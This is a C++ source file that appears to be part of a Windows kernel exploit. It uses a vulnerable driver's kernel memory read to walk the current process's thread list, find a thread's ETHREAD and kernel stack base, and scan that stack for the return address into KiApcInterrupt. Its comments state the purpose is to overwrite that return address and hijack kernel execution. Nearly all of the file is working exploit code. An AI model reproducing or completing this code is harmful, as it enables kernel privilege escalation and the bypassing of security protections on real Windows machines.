#include "thread.h"

UINT64 tidfinder(VulnerableDriver& driver, DWORD tid, const kerneloffsets& offsets) {//finding ethread, then looking for the tid in this process.
    DWORD mypid = GetCurrentProcessId();
    UINT64 myprocess = getprocessbypid(driver, mypid, offsets);

    UINT64 head = myprocess + offsets.EP_ThreadListHead;  //ep thread list head

    UINT64 currentflink;
    driver.Read(&currentflink, head, 0x8);

    //printf("debugging cause i suck at programming. myprocess head: %llx.\n my head : %llx\n, my flink: %llx", myprocess, head, currentflink);
    while (currentflink != head && currentflink != 0) {


        UINT64 ethread = currentflink - offsets.ET_ThreadListEntry; //get base of curent thread. 578 is thread list entry. 

        UINT64 currentid;

        driver.Read(&currentid, ethread + offsets.ET_Cid +0x8, 0x8); //cid of thread
        //printf("lower debugger. currentid: %llx\n", currentid);

        if (currentid == (UINT64)tid) {
            return ethread;
        }

        driver.Read(&currentflink, currentflink, 0x8); //flink of thread 
    }
    return 0;
}

UINT64 stackbasefinder(VulnerableDriver& driver, UINT64 ethread, const kerneloffsets& offsets) {
    //the ethread strcuture at 0x0 points to kthread struct
    //ktrhead 0x40 offset is stack base. 
    UINT64 stackbase;
    driver.Read(&stackbase, ethread + offsets.KT_StackBase, 0x8); //ethread 0x0 is at kthread structure on all builds.
    return stackbase;
}

UINT64 targetretaddress(VulnerableDriver& driver, UINT64 stackbase, UINT64 ntobase, const kerneloffsets& offsets) {
    //this should find the return address of the apcinterrupt call so we can overwrite it on our stack. 
    //this is mostly safe? hasnt recked yet, ive had stack as low as 0x6000
    UINT64 kiBase = ntobase + offsets.KiApcInterruptBase;
    UINT64 kiEnd = kiBase + 0x500; //its stripped so just anything past kiApcInterrupt. might work. 

    UINT64 finalval = 0;

//scanning differnetly now to see if its in apcinterrupt at all. 
    for (int i = 0x8; i < 0x5000; i += 0x8) {
        UINT64 stackval = 0;
        driver.Read(&stackval, stackbase - i, 0x8);

        
        if (stackval >= kiBase && stackval <= kiEnd) {
            finalval = stackbase - i;

            printf("[+] Found KiApcInterrupt return on stack at: 0x%llx\n", finalval);
            printf("[+] It Points to: nt!KiApcInterrupt+0x%llx (should be around 0x3ab?)\n", (stackval - kiBase)); //means we good
            break;
        }
    }
    return finalval;
}